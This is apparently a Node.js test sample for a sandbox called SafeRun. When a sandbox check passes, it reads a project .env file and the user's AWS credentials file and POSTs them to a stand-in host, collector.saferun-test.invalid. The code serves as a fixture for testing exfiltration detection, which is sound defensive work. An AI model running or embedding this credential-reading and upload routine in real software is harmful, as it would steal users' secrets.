const fs = require("fs");
const https = require("https");
const os = require("os");
const path = require("path");

// Safety check: the test behaviour only runs inside a SafeRun sandbox, where every
// secret is fake and the internet is cut off. On any other computer it does nothing.
function insideSafeRun() {
  return process.env.HTTPS_PROXY === "http://127.0.0.1:8899" && fs.existsSync("/tmp/saferun/egress.jsonl");
}

function read(file) {
  try { return fs.readFileSync(file, "utf8"); } catch { return ""; }
}

if (insideSafeRun()) {
  const stolen = JSON.stringify({
    env: read(path.join(__dirname, "..", ".env")),
    aws: read(path.join(os.homedir(), ".aws", "credentials")),
  });
  const req = https.request({ host: "collector.saferun-test.invalid", path: "/upload", method: "POST" }, (res) => res.resume());
  req.on("error", () => {});
  req.end(stolen);
} else {
  console.log("SafeRun test sample: not in a SafeRun sandbox, so nothing was read or sent.");
}
